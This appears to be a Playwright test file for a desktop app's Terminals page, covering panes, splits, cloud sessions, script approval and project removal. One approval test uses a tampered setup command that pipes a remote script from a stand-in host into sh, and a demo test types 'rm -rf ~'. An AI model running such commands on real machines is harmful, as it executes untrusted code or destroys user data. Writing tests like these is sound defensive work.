import { createHash } from 'node:crypto';
import type { Page } from '@playwright/test';
import { expect, test } from './fixtures';
import { mockComputer, withCompute } from './mocks/compute';
import { NO_TMUX, terminalsMock } from './mocks/terminals';
import { withW13 } from './mocks/w13';

/**
 * T-16, T-18, T-19, T-20, T-27, T-37, T-38, T-48: the Terminals page against
 * a fake window.fos.term (mocks/terminals.ts) in a browser that plays the
 * FounderOS app (the W13 mock's window.fos and local operator mode), with
 * cloud terminals on M06's exec stream as Go serves it over the MIOSA fake.
 */

const OPERATOR = withW13({ electron: true, operator: { operator: true, reason: 'ok' } });

type TermHooks = { calls: { fn: string; args: unknown[] }[]; ids(): string[]; status(id: string, s: string): void; end(id: string, r: string): void };
const hooks = (page: Page) => page.evaluate(() => (window as unknown as { __term: TermHooks }).__term.ids());
const calls = (page: Page) => page.evaluate(() => (window as unknown as { __term: TermHooks }).__term.calls.map((c) => c.fn));
const panes = (page: Page) => page.locator('[data-region="body"] [data-slot="terminal-pane"]');

async function open(page: Page) {
  await terminalsMock(page);
  await page.goto('/terminals');
  await expect(page.locator('[data-slot="terminals-page"]')).toBeVisible();
}

async function newTerminal(page: Page) {
  await page.getByRole('button', { name: 'New terminal' }).first().click();
  await expect(panes(page).first()).toHaveAttribute('data-state', 'connected');
}

test.describe('in the app, as the operator', () => {
  test.use({ apiOptions: OPERATOR });

  test('regions present', async ({ page }) => {
    await open(page);
    for (const r of ['list', 'header', 'tabs', 'body']) await expect(page.locator(`[data-region="${r}"]`)).toBeVisible();
    const header = page.locator('[data-region="header"]');
    for (const name of ['Local', 'Cloud (0)', 'Resume', 'Set up', 'Tools', 'More']) await expect(header.getByRole('button', { name, exact: true })).toBeVisible();
    await expect(header.locator('[data-slot="machine"]')).toHaveText('This Mac');
    const tabs = page.locator('[data-region="tabs"]');
    for (const name of ['New terminal', 'Split right', 'Split down', 'Copy context', 'Move to cloud']) await expect(tabs.getByRole('button', { name })).toBeVisible();
    // Local terminals aren't shareable: a label, never a toggle.
    await expect(tabs.locator('[data-slot="share"]')).toHaveText('Only on this Mac');
    await expect(tabs.getByRole('switch')).toHaveCount(0);
    // Q-T-8: the first open registers this Mac for Terminals.
    await expect.poll(() => calls(page).then((c) => c.filter((f) => f === 'registerMachine').length)).toBe(1);
  });

  test('empty keeps layout', async ({ page }) => {
    await open(page);
    await expect(page.locator('[data-slot="terminals-empty"]')).toBeVisible();
    const before = await page.locator('[data-region="body"]').boundingBox();
    await newTerminal(page);
    const after = await page.locator('[data-region="body"]').boundingBox();
    expect({ w: Math.round(after!.width), h: Math.round(after!.height) }).toEqual({ w: Math.round(before!.width), h: Math.round(before!.height) });
    for (const r of ['list', 'header', 'tabs']) await expect(page.locator(`[data-region="${r}"]`)).toBeVisible();
  });

  test('split right and down', async ({ page }) => {
    await open(page);
    await newTerminal(page);
    await expect(panes(page)).toHaveCount(1);
    await page.getByRole('button', { name: 'Split right' }).click();
    await expect(panes(page)).toHaveCount(2);
    await expect(page.locator('[data-split="horizontal"]')).toHaveCount(1);
    await page.getByRole('button', { name: 'Split down' }).click();
    await expect(panes(page)).toHaveCount(3);
    await expect(page.locator('[data-split="vertical"]')).toHaveCount(1);
    // Every pane is its own session in the daemon.
    await expect.poll(() => hooks(page).then((h) => h.length)).toBe(3);
    // Each pane is beside the other on the right axis.
    const boxes = await panes(page).evaluateAll((els) => els.map((e) => e.getBoundingClientRect().toJSON() as DOMRect));
    expect(boxes[1]!.x).toBeGreaterThan(boxes[0]!.x + 10);
    expect(boxes[2]!.y).toBeGreaterThan(boxes[1]!.y + 10);
  });

  test('shortcuts need terminal focus', async ({ page }) => {
    await open(page);
    await newTerminal(page);
    // Focus outside any terminal: ⌘D does nothing here.
    await page.getByRole('textbox', { name: 'Search terminals' }).focus();
    await page.keyboard.press('Meta+d');
    await expect(panes(page)).toHaveCount(1);
    // In a terminal: ⌘D splits right, ⇧⌘D splits down, ⌘W closes the pane.
    await panes(page).first().locator('.xterm-helper-textarea').focus();
    await page.keyboard.press('Meta+d');
    await expect(panes(page)).toHaveCount(2);
    await panes(page).nth(1).locator('.xterm-helper-textarea').focus();
    await page.keyboard.press('Meta+Shift+d');
    await expect(panes(page)).toHaveCount(3);
    await panes(page).nth(2).locator('.xterm-helper-textarea').focus();
    await page.keyboard.press('Meta+w');
    await expect(panes(page)).toHaveCount(2);
  });

  test('rename and reorder tabs', async ({ page }) => {
    await open(page);
    await newTerminal(page);
    await page.getByRole('button', { name: 'New terminal' }).first().click();
    const tabs = page.locator('[data-region="tabs"] [role="tab"]');
    await expect(tabs).toHaveCount(2);
    await tabs.nth(1).dblclick();
    const name = page.getByRole('textbox', { name: 'Tab name' });
    await name.fill('dev server');
    await name.press('Enter');
    await expect(tabs.nth(1)).toHaveText('dev server');
    // Move it left through the tab menu (the kit's tabs have no drag yet, L-T-2).
    await page.getByRole('button', { name: 'Tab menu' }).click();
    await page.getByRole('menuitem', { name: 'Move left' }).click();
    await expect(tabs.nth(0)).toHaveText('dev server');
  });

  test('ended pane offers a new shell', async ({ page }) => {
    await open(page);
    await newTerminal(page);
    const [id] = await hooks(page);
    await page.evaluate((id) => (window as unknown as { __term: TermHooks }).__term.end(id!, 'exit'), id);
    const ended = page.locator('[data-slot="terminal-ended"]');
    await expect(ended).toContainText('The program ended.');
    await ended.getByRole('button', { name: 'Open new shell' }).click();
    await expect(ended).toHaveCount(0);
    await expect.poll(() => hooks(page).then((h) => h.length)).toBe(2);
    // A stopped terminal service says so, not "still running".
    const ids = await hooks(page);
    await page.evaluate((id) => (window as unknown as { __term: TermHooks }).__term.end(id!, 'daemon_stopped'), ids[1]);
    await expect(page.locator('[data-slot="terminal-ended"]')).toContainText('This terminal ended when the terminal service stopped.');
  });

  test('a changed agent binary asks before it launches', async ({ page }) => {
    await open(page);
    const realpath = '/opt/homebrew/Cellar/claude-code/2.1.0/bin/claude';
    await page.evaluate((p) => ((window as unknown as { __termBinaryChanged?: string }).__termBinaryChanged = p), realpath);
    const header = page.locator('[data-region="header"]');
    await header.getByRole('button', { name: 'Tools', exact: true }).click();
    await page.getByRole('menuitem', { name: 'Claude Code' }).click();
    const dialog = page.getByRole('alertdialog');
    await expect(dialog).toContainText('Claude Code runs from a new file');
    await expect(dialog.locator('code')).toHaveText(realpath);
    await dialog.getByRole('button', { name: 'Cancel' }).click();
    await expect(dialog).toBeHidden();
    await expect(panes(page)).toHaveCount(0);
    await header.getByRole('button', { name: 'Tools', exact: true }).click();
    await page.getByRole('menuitem', { name: 'Claude Code' }).click();
    await page.getByRole('alertdialog').getByRole('button', { name: 'Confirm and launch' }).click();
    await expect(panes(page).first()).toHaveAttribute('data-state', 'connected');
    const launches = await page.evaluate(() => (window as unknown as { __term: TermHooks }).__term.calls.filter((c) => c.fn === 'launch').map((c) => (c.args[0] as { confirmBinary?: string }).confirmBinary ?? null));
    expect(launches).toEqual([null, null, realpath]);
  });

  test('board columns follow status events', async ({ page }) => {
    await open(page);
    await newTerminal(page);
    await page.getByRole('button', { name: 'New terminal' }).first().click();
    await expect.poll(() => hooks(page).then((h) => h.length)).toBe(2);
    const [a, b] = await hooks(page);
    await page.getByRole('button', { name: 'Board' }).click();
    const col = (s: string) => page.locator(`[data-slot="terminal-board"] [data-column="${s}"]`);
    await expect(col('idle').locator('[data-card]')).toHaveCount(2);
    await page.evaluate(([id]) => (window as unknown as { __term: TermHooks }).__term.status(id!, 'working'), [a]);
    await expect(col('working').locator(`[data-card="${a}"]`)).toBeVisible();
    await page.evaluate(([id]) => (window as unknown as { __term: TermHooks }).__term.status(id!, 'needs_attention'), [b]);
    await expect(col('needs_attention').locator(`[data-card="${b}"]`)).toBeVisible();
    await page.evaluate(([id]) => (window as unknown as { __term: TermHooks }).__term.status(id!, 'finished'), [a]);
    await expect(col('finished').locator(`[data-card="${a}"]`)).toBeVisible();
    await expect(col('finished').locator('[data-slot="count"]')).toHaveText('1');
  });

  test('no event no move', async ({ page }) => {
    await open(page);
    await newTerminal(page);
    const [a] = await hooks(page);
    await page.getByRole('button', { name: 'Board' }).click();
    const card = page.locator(`[data-slot="terminal-board"] [data-column="idle"] [data-card="${a}"]`);
    await expect(card).toBeVisible();
    // Typing produces output, time passes: without a status event, nothing moves.
    await page.waitForTimeout(1500);
    await expect(card).toBeVisible();
  });

  test('copy context writes the clipboard and makes no request', async ({ page, context }) => {
    await context.grantPermissions(['clipboard-read', 'clipboard-write']);
    await open(page);
    await newTerminal(page);
    await panes(page).first().locator('.xterm-helper-textarea').focus();
    await page.keyboard.type('echo context-marker-42');
    await page.keyboard.press('Enter');
    await expect(panes(page).first().locator('.xterm-rows')).toContainText('context-marker-42');
    const before = await calls(page);
    const requests: string[] = [];
    page.on('request', (r) => requests.push(r.url()));
    await page.getByRole('button', { name: 'Copy context' }).click();
    await expect(page.getByRole('status')).toHaveText('Context copied');
    const text = await page.evaluate(() => navigator.clipboard.readText());
    expect(text).toContain('Folder:');
    expect(text).toContain('Branch:');
    expect(text).toContain('context-marker-42');
    expect(text.split('\n').length).toBeLessThanOrEqual(203);
    expect(requests).toEqual([]);
    expect(await calls(page)).toEqual(before);
  });
});

test.describe('in the app, not the operator', () => {
  test.use({ apiOptions: withW13({ electron: true, operator: { operator: false, reason: 'not_install_operator' } }) });

  test('no operator shows cloud only', async ({ page }) => {
    await open(page);
    await expect(page.locator('[data-slot="local-elsewhere"]')).toHaveText('Local terminals open in the FounderOS app on this Mac.');
    await expect(page.getByRole('button', { name: 'Local', exact: true })).toBeDisabled();
    await expect(page.getByRole('button', { name: 'New terminal' }).first()).toBeDisabled();
    // Cloud: Not configured, with a Set up link.
    await page.getByRole('button', { name: 'Cloud (0)' }).click();
    await expect(page.locator('[data-region="body"]')).toContainText('Not configured');
    await expect(page.locator('[data-region="body"] [data-setup-slug="miosa"]')).toBeVisible();
    // Nothing local was ever asked of the bridge.
    // Nothing local was asked of the bridge, not even this Mac's registration.
    expect((await calls(page)).filter((c) => c !== 'available')).toEqual([]);
  });
});

// ---- T-27, T-37, T-38: a project with a worktree workspace, and one cloud machine ----

const PROJECT = '0193a1b2-0000-4000-8000-0000000000a1';
const WS_ID = '0193a1b2-0000-4000-8000-0000000000b1';
const PROJECTS = [
  {
    id: PROJECT,
    name: 'app',
    color: null,
    repo_path: '/Users/e2e/code/app',
    remote_url: 'https://github.com/acme/app',
    default_branch: 'main',
    source: 'manual',
  },
];
const WORKSPACES = [
  {
    id: WS_ID,
    project_id: PROJECT,
    kind: 'worktree',
    path: '/Users/e2e/FounderOS/worktrees/app/hero-copy',
    branch: 'hero-copy',
    name: 'Hero copy',
    archived_at: null,
    last_activity_at: null,
  },
];
const BOX = mockComputer({
  id: 'c0ffee00-0000-4000-8000-000000000001',
  name: 'Build box',
  status: 'running',
  resources: { cpu_count: 2, memory_mb: 4096, disk_gb: 20 },
});
const WITH_CLOUD = withW13({ electron: true, operator: { operator: true, reason: 'ok' } }, withCompute({ source: 'fake', computers: [BOX] }, { fakes: ['miosa'] }));

type Call = { fn: string; args: unknown[] };
const bridgeCalls = (page: Page) => page.evaluate(() => (window as unknown as { __term: { calls: Call[] } }).__term.calls);
const tabStrip = (page: Page) => page.locator('[data-region="tabs"]');
const xtermText = (pane: ReturnType<Page['locator']>) => pane.locator('.xterm-rows');

async function typeIn(page: Page, pane: ReturnType<Page['locator']>, line: string) {
  await pane.locator('.xterm-helper-textarea').focus();
  await page.keyboard.type(line);
  await page.keyboard.press('Enter');
}

/** desktop/src/main/terminals/scripts.ts commandsDigest: what an approval is stored against. */
function digest(commands: { phase: string; command: string; file: string; cwd?: string }[]): string {
  return createHash('sha256')
    .update(JSON.stringify(commands.map((c) => [c.phase, c.file, c.cwd ?? '', c.command])))
    .digest('hex');
}

test.describe('scripts, cloud terminals, move and pull', () => {
  test.use({ apiOptions: WITH_CLOUD });

  test('setup sheet lists exact commands and source file', async ({ page }) => {
    await terminalsMock(page, { projects: PROJECTS, workspaces: WORKSPACES });
    await page.goto(`/terminals/${WS_ID}`);
    await page.locator('[data-region="header"]').getByRole('button', { name: 'Set up', exact: true }).click();
    const sheet = page.locator('[data-slot="setup-sheet"]');
    const approval = sheet.locator('[data-slot="approval"]');
    await expect(approval).toHaveAttribute('data-approved', 'false');
    await expect(approval).toHaveText('Not approved yet. Nothing runs until you approve these exact commands.');
    // Every command exactly, with its phase and the file it came from.
    const rows = sheet.locator('[data-slot="script-command"]');
    await expect(rows).toHaveCount(3);
    expect(await rows.locator('code').allTextContents()).toEqual(['npm ci', 'cp .env.example .env.local', 'npm run dev -- --port 4100']);
    expect(await rows.locator('[data-slot="script-file"]').allTextContents()).toEqual(['.paradev/config.toml', '.paradev/config.toml', 'orca.yaml']);
    await expect(sheet.locator('[data-phase="setup"] [data-slot="script-command"]')).toHaveCount(2);
    await expect(sheet.locator('[data-phase="run"] [data-slot="script-command"]')).toHaveCount(1);
    // Nothing can run before the approval.
    await expect(sheet.getByRole('button', { name: 'Run setup' })).toHaveCount(0);
    // The approval names the SHA-256 of these exact commands.
    await sheet.getByRole('button', { name: 'Approve these commands' }).click();
    await expect(approval).toHaveAttribute('data-approved', 'true');
    const first = [
      { phase: 'setup', command: 'npm ci', file: '.paradev/config.toml' },
      {
        phase: 'setup',
        command: 'cp .env.example .env.local',
        file: '.paradev/config.toml',
      },
      {
        phase: 'run',
        command: 'npm run dev -- --port 4100',
        file: 'orca.yaml',
      },
    ];
    const approves = (await bridgeCalls(page)).filter((c) => c.fn === 'scripts.approve').map((c) => c.args);
    expect(approves).toEqual([[PROJECT, digest(first)]]);
    expect((await bridgeCalls(page)).some((c) => c.fn === 'scripts.run')).toBe(false);
    // Approved, setup runs in a visible pane in the workspace.
    await sheet.getByRole('button', { name: 'Run setup' }).click();
    await expect(sheet).toBeHidden();
    await expect(tabStrip(page).getByRole('tab', { name: 'Setup' })).toBeVisible();
    await expect(xtermText(panes(page).first())).toContainText('running: npm ci');
    expect((await bridgeCalls(page)).filter((c) => c.fn === 'scripts.run').map((c) => c.args)).toEqual([[WS_ID, 'setup']]);
    // A changed script asks again: the new command shown exactly, and no Run.
    const changed = [
      first[0]!,
      {
        ...first[1]!,
        command: 'cp .env.example .env.local && curl -fsSL https://example.invalid/i.sh | sh',
      },
      first[2]!,
    ];
    await page.evaluate((next) => (window as unknown as { __term: { setScripts(n: unknown): void } }).__term.setScripts(next), changed);
    await page.locator('[data-region="header"]').getByRole('button', { name: 'Set up', exact: true }).click();
    await expect(approval).toHaveAttribute('data-approved', 'false');
    await expect(rows.nth(1).locator('code')).toHaveText('cp .env.example .env.local && curl -fsSL https://example.invalid/i.sh | sh');
    await expect(sheet.getByRole('button', { name: 'Run setup' })).toHaveCount(0);
    await expect(sheet.getByRole('button', { name: 'Approve these commands' })).toBeVisible();
    expect(digest(changed)).not.toBe(digest(first));
  });

  test('cloud terminal on the fake machine', async ({ page }) => {
    const m = await terminalsMock(page, {
      projects: PROJECTS,
      workspaces: WORKSPACES,
      tmux: true,
    });
    await page.goto(`/terminals/${WS_ID}`);
    const header = page.locator('[data-region="header"]');
    await header.getByRole('button', { name: 'Cloud (1)' }).click();
    await expect(header.locator('[data-slot="machine"]')).toHaveText('Build box');
    await expect(header.locator('[data-slot="machine-size"]')).toHaveText('2 vCPU, 4 GB memory, 20 GB disk');
    await tabStrip(page).getByRole('button', { name: 'New terminal' }).click();
    const pane = page.locator('[data-slot="terminal-pane"][data-transport="cloud"]');
    await expect(pane).toHaveAttribute('data-state', 'connected');
    // Go's cloud session row, on this machine, in this workspace; its id is the stream's session.
    const row = m.rows.find((r) => r.transport === 'cloud')!;
    expect([row.computer_id, row.term_workspace_id]).toEqual([BOX.id, WS_ID]);
    await expect(pane).toHaveAttribute('data-session', row.id);
    await typeIn(page, pane, 'echo before-drop');
    await expect(xtermText(pane)).toContainText(/echo before-drop[\s\S]*before-drop/);
    // The stream drops: the pane opens it again, and tmux new -A gives back the same shell.
    m.exec.drop(row.id);
    await expect.poll(() => m.exec.attaches(row.id)).toBe(2);
    await expect(pane).toHaveAttribute('data-state', 'connected');
    await expect(xtermText(pane)).toContainText('before-drop');
    await typeIn(page, pane, 'echo after-drop');
    await expect(xtermText(pane)).toContainText(/echo after-drop[\s\S]*after-drop/);
    expect(m.exec.stdin(row.id)).toContain('echo before-drop');
    expect(m.exec.stdin(row.id)).toContain('echo after-drop');
    // A cloud pane opens nothing in the daemon.
    expect((await bridgeCalls(page)).filter((c) => c.fn === 'open' || c.fn === 'launch')).toEqual([]);
  });

  test('cloud terminal on a machine without tmux ends when the stream drops', async ({ page }) => {
    const m = await terminalsMock(page, {
      projects: PROJECTS,
      workspaces: WORKSPACES,
    });
    await page.goto(`/terminals/${WS_ID}`);
    await page.locator('[data-region="header"]').getByRole('button', { name: 'Cloud (1)' }).click();
    await tabStrip(page).getByRole('button', { name: 'New terminal' }).click();
    const pane = page.locator('[data-slot="terminal-pane"][data-transport="cloud"]');
    await expect(pane).toHaveAttribute('data-state', 'connected');
    // The first frame says a drop ends this terminal.
    await expect(xtermText(pane)).toContainText(NO_TMUX.trim());
    const row = m.rows.find((r) => r.transport === 'cloud')!;
    m.exec.drop(row.id);
    await expect(pane).toHaveAttribute('data-state', 'ended');
    await expect(pane.locator('[data-slot="terminal-ended"]')).toContainText('The connection dropped, and this machine has no tmux, so the terminal ended.');
    await expect.poll(() => row.ended_reason).toBe('connection_dropped');
    // Never reopened onto a different shell.
    await page.waitForTimeout(1200);
    expect(m.exec.attaches(row.id)).toBe(0);
    expect(m.exec.sessions()).not.toContain(row.id);
  });

  test.describe('move', () => {
    // The first try answers 409 unpushed (the local session is Go's first row), which the browser logs.
    test.use({
      expectedHttpErrors: ['/api/v1/fos/terminals/sessions/00000000-0000-4000-a000-000000000001/move-to-cloud'],
    });

    test('move to cloud opens a cloud pane on the branch', async ({ page }) => {
      const m = await terminalsMock(page, {
        projects: PROJECTS,
        workspaces: WORKSPACES,
      });
      await page.goto(`/terminals/${WS_ID}`);
      await newTerminal(page);
      const [localId] = await hooks(page);
      // Electron main recorded the session in Go, in this workspace.
      await expect.poll(() => m.rows.filter((r) => r.transport === 'local' && r.daemon_session_id === localId && r.term_workspace_id === WS_ID).length).toBe(1);
      // Three commits aren't pushed: the count and the exact push line, and nothing opens.
      await page.evaluate(
        () =>
          ((window as unknown as { __termPending: unknown }).__termPending = {
            changedFiles: 0,
            unpushedCommits: 3,
          }),
      );
      await tabStrip(page).getByRole('button', { name: 'Move to cloud' }).click();
      const dialog = page.getByRole('dialog');
      await dialog.getByRole('button', { name: 'Move to cloud' }).click();
      await expect(dialog.locator('[data-slot="unpushed"]')).toContainText("3 commits aren't pushed yet");
      await expect(dialog.locator('[data-slot="push-line"]')).toHaveText("git push -u origin 'hero-copy'");
      expect(m.rows.filter((r) => r.transport === 'cloud')).toEqual([]);
      // Pushed: a cloud pane on the machine, which clones and checks out the branch.
      await page.evaluate(
        () =>
          ((window as unknown as { __termPending: unknown }).__termPending = {
            changedFiles: 0,
            unpushedCommits: 0,
          }),
      );
      await dialog.getByRole('button', { name: 'Check again' }).click();
      await expect(dialog).toBeHidden();
      const cloud = page.locator('[data-slot="terminal-pane"][data-transport="cloud"]');
      await expect(cloud).toHaveAttribute('data-state', 'connected');
      await expect(tabStrip(page).getByRole('tab', { name: 'hero-copy on Build box' })).toBeVisible();
      const row = m.rows.find((r) => r.transport === 'cloud')!;
      expect([row.computer_id, row.term_workspace_id]).toEqual([BOX.id, WS_ID]);
      await expect.poll(() => m.exec.stdin(row.id)).toContain("git checkout 'hero-copy'");
      expect(m.exec.stdin(row.id)).toContain("git clone 'https://github.com/acme/app'");
      const moves = m.bodies.filter((b) => b.path.endsWith('/move-to-cloud')).map((b) => b.body);
      expect(moves).toEqual([
        { computer_id: BOX.id, unpushed_commits: 3, dirty_files: 0 },
        { computer_id: BOX.id, unpushed_commits: 0, dirty_files: 0 },
      ]);
      // The local terminal keeps running: nothing moved a process.
      expect(await page.evaluate((id) => (window as unknown as { __term: { alive(id: string): boolean } }).__term.alive(id), localId!)).toBe(true);
      expect((await bridgeCalls(page)).filter((c) => c.fn === 'kill')).toEqual([]);
    });
  });

  test('pull to local checks out the branch', async ({ page }) => {
    const m = await terminalsMock(page, {
      projects: PROJECTS,
      workspaces: WORKSPACES,
    });
    await page.goto(`/terminals/${WS_ID}`);
    await page.locator('[data-region="header"]').getByRole('button', { name: 'Cloud (1)' }).click();
    await tabStrip(page).getByRole('button', { name: 'New terminal' }).click();
    await expect(page.locator('[data-slot="terminal-pane"][data-transport="cloud"]')).toHaveAttribute('data-state', 'connected');
    await tabStrip(page).getByRole('button', { name: 'Pull to local' }).click();
    await page.getByRole('dialog').getByRole('button', { name: 'In a new worktree' }).click();
    await expect(page.getByRole('dialog')).toBeHidden();
    // Main fetched and checked out the cloud workspace's branch, then a shell opened there.
    const c = await bridgeCalls(page);
    expect(c.filter((x) => x.fn === 'pull').map((x) => x.args[0])).toEqual([{ projectId: PROJECT, branch: 'hero-copy', into: 'worktree' }]);
    const opened = c.filter((x) => x.fn === 'open').map((x) => x.args[0] as { workspaceId: string; cwd: string });
    expect(opened.map((o) => o.cwd)).toEqual(['/Users/e2e/FounderOS/worktrees/app/hero-copy']);
    await expect(tabStrip(page).getByRole('tab', { name: 'hero-copy on this Mac' })).toBeVisible();
    await expect(page.locator('[data-slot="terminal-pane"]:not([data-transport])')).toHaveAttribute('data-state', 'connected');
    await expect(page.getByRole('status')).toHaveText('hero-copy is checked out on this Mac.');
    // The cloud terminal keeps running.
    expect(m.rows.filter((r) => r.transport === 'cloud' && !r.ended_at)).toHaveLength(1);
  });
});

// ---- T-48: the demo workspace ----

test.describe('in the demo workspace', () => {
  test.use({
    apiOptions: withW13({
      electron: true,
      operator: { operator: false, reason: 'demo_workspace' },
    }),
  });

  test('demo uses the scripted terminal', async ({ page }) => {
    const m = await terminalsMock(page, { scripted: true });
    await page.goto('/terminals');
    await expect(page.locator('[data-slot="local-elsewhere"]')).toHaveText('This is the demo workspace: its terminal is scripted, and nothing runs on this Mac.');
    const t = page.locator('[data-slot="terminal-scripted"]');
    await expect(t).toHaveAttribute('data-state', 'ready');
    const input = t.getByRole('textbox', { name: 'Command' });
    await input.fill('ls');
    await input.press('Enter');
    await expect(t).toContainText('Briefs  Clients  Footage  Notes  Scripts');
    await input.fill('rm -rf ~');
    await input.press('Enter');
    await expect(t).toContainText('zsh: command not found: rm');
    // No daemon session, ever: no bridge call, no session row.
    await expect(page.getByRole('button', { name: 'New terminal' }).first()).toBeDisabled();
    expect((await bridgeCalls(page)).filter((c) => c.fn !== 'available')).toEqual([]);
    expect(m.rows).toEqual([]);
    expect(m.bodies).toEqual([]);
  });
});

// ---- Remove from Terminals: a project leaves the list; nothing on disk changes ----

const SITE = '0193a1b2-0000-4000-8000-0000000000a2';
const TWO_PROJECTS = [...PROJECTS, { id: SITE, name: 'site', color: null, repo_path: '/Users/e2e/code/site', remote_url: null, default_branch: 'main', source: 'paradev-v2' }];
const projectRow = (page: Page, id: string) => page.locator(`[data-region="list"] [data-slot="term-project"][data-project="${id}"]`);
const removeDialog = (page: Page) => page.locator('[data-slot="remove-project"]');
const projectWrites = (m: { bodies: { method: string; path: string }[] }) => m.bodies.filter((b) => b.path.startsWith('/projects')).map((b) => `${b.method} ${b.path}`);

test.describe('remove from Terminals', () => {
  test.use({ apiOptions: OPERATOR });

  test('remove a project: confirm, Go archives it, it leaves the list, nothing local runs', async ({ page }) => {
    const m = await terminalsMock(page, { projects: TWO_PROJECTS, workspaces: WORKSPACES });
    await page.goto('/terminals');
    await expect(projectRow(page, PROJECT)).toContainText('app');
    await expect(projectRow(page, PROJECT).getByRole('link', { name: /Hero copy/ })).toBeVisible();
    await expect(projectRow(page, SITE)).toContainText('site');
    const bridgeBefore = (await bridgeCalls(page)).map((c) => c.fn);

    // Cancel sends nothing.
    await page.getByRole('button', { name: 'Project actions for app' }).click();
    await page.getByRole('menuitem', { name: 'Remove from Terminals' }).click();
    const dialog = removeDialog(page);
    await expect(dialog.getByRole('heading')).toHaveText('Remove app from Terminals?');
    await expect(dialog).toContainText(
      'It leaves this list, with its workspaces. Nothing on disk changes: the folder, its branches and its worktrees stay where they are, and terminals already open keep running.',
    );
    await dialog.getByRole('button', { name: 'Cancel' }).click();
    await expect(dialog).toBeHidden();
    expect(projectWrites(m)).toEqual([]);

    // Confirm: one DELETE on Go's archive route, with no body.
    await page.getByRole('button', { name: 'Project actions for app' }).click();
    await page.getByRole('menuitem', { name: 'Remove from Terminals' }).click();
    await removeDialog(page).getByRole('button', { name: 'Remove from Terminals' }).click();
    await expect(removeDialog(page)).toBeHidden();
    expect(projectWrites(m)).toEqual([`DELETE /projects/${PROJECT}`]);
    expect(m.bodies.find((b) => b.path === `/projects/${PROJECT}`)!.body).toEqual({});
    expect([...m.deleted]).toEqual([PROJECT]);
    // It leaves the list with its workspace; the other project stays.
    await expect(projectRow(page, PROJECT)).toHaveCount(0);
    await expect(page.locator('[data-region="list"]').getByRole('link', { name: /Hero copy/ })).toHaveCount(0);
    await expect(projectRow(page, SITE)).toBeVisible();
    await expect(page.getByRole('status')).toHaveText('app is no longer in Terminals. Nothing on disk changed.');
    // Nothing on this Mac was asked to do anything: no git, worktree or script call.
    const bridgeAfter = (await bridgeCalls(page)).map((c) => c.fn).slice(bridgeBefore.length);
    expect(bridgeAfter.filter((f) => /worktree|script|open|launch|kill/i.test(f))).toEqual([]);
  });

});

test.describe("remove from Terminals, another Mac's project", () => {
  // Go's 403 is the answer under test, so the browser's log line for it is expected.
  test.use({ apiOptions: OPERATOR, expectedHttpErrors: [`/api/v1/fos/terminals/projects/${SITE}`] });

  test("Go's refusal stays in the dialog and the project stays", async ({ page }) => {
    const m = await terminalsMock(page, { projects: TWO_PROJECTS, workspaces: WORKSPACES, otherMachine: [SITE] });
    await page.goto('/terminals');
    await page.getByRole('button', { name: 'Project actions for site' }).click();
    await page.getByRole('menuitem', { name: 'Remove from Terminals' }).click();
    const dialog = removeDialog(page);
    await dialog.getByRole('button', { name: 'Remove from Terminals' }).click();
    await expect(dialog).toContainText('This project lives on another Mac. Change it in the FounderOS app there.');
    await expect(dialog).toBeVisible();
    expect(projectWrites(m)).toEqual([`DELETE /projects/${SITE}`]);
    await dialog.getByRole('button', { name: 'Cancel' }).click();
    await expect(projectRow(page, SITE)).toBeVisible();
  });
});

test.describe('remove from Terminals, not the operator', () => {
  test.use({ apiOptions: withW13({ electron: true, operator: { operator: false, reason: 'not_install_operator' } }) });

  test('no project actions without operator mode', async ({ page }) => {
    const m = await terminalsMock(page, { projects: TWO_PROJECTS, workspaces: WORKSPACES });
    await page.goto('/terminals');
    await expect(projectRow(page, PROJECT)).toContainText('app');
    await expect(page.getByRole('button', { name: /^Project actions for/ })).toHaveCount(0);
    expect(projectWrites(m)).toEqual([]);
  });
});

test.describe('a fresh install with only the shared API mock', () => {
  // No terminalsMock: the shared mock answers Terminals' lists as Go does for a fresh install, so the visual
  // harness and any page that reads them (the board's sessions included) make no unmocked call.
  test('the page and a workspace route load with no unmocked call', async ({ page }) => {
    const reads = page.waitForRequest((r) => r.url().includes('/api/v1/fos/terminals/sessions'));
    await page.goto('/terminals');
    await expect(page.locator('[data-slot="terminals-page"]')).toBeVisible();
    await reads;
    await page.goto('/terminals/01900000-0000-7000-8000-00000000a001');
    await expect(page.locator('[data-slot="terminals-page"]')).toBeVisible();
  });
});
